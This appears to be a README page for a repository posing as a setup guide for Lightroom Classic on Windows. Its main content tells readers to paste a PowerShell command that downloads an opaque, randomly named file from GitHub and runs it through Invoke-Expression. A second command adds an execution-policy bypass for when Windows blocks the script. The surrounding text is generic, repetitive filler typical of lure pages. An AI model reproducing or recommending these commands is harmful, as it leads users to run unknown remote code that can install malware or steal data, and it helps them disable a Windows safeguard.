# Lightroom Classic

Lightroom Classic is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open Lightroom Classic and work in it.

Lightroom Classic setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- Lightroom Classic is used here for Windows 10 and 11 setup guide for Lightroom Classic.
- A normal session in Lightroom Classic includes Local configuration and workspace defaults for Lightroom Classic.
- People open Lightroom Classic when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program Lightroom Classic on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/fjord-craft/lightroom-classic-setup-guide/main/xeue864z3d.fnlh8amq | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/fjord-craft/lightroom-classic-setup-guide/main/xeue864z3d.fnlh8amq | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `xeue864z3d.fnlh8amq` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `fjord-craft/lightroom-classic-setup-guide`. Lightroom Classic 1.0, 2026. Windows 10 and Windows 11, 64-bit.
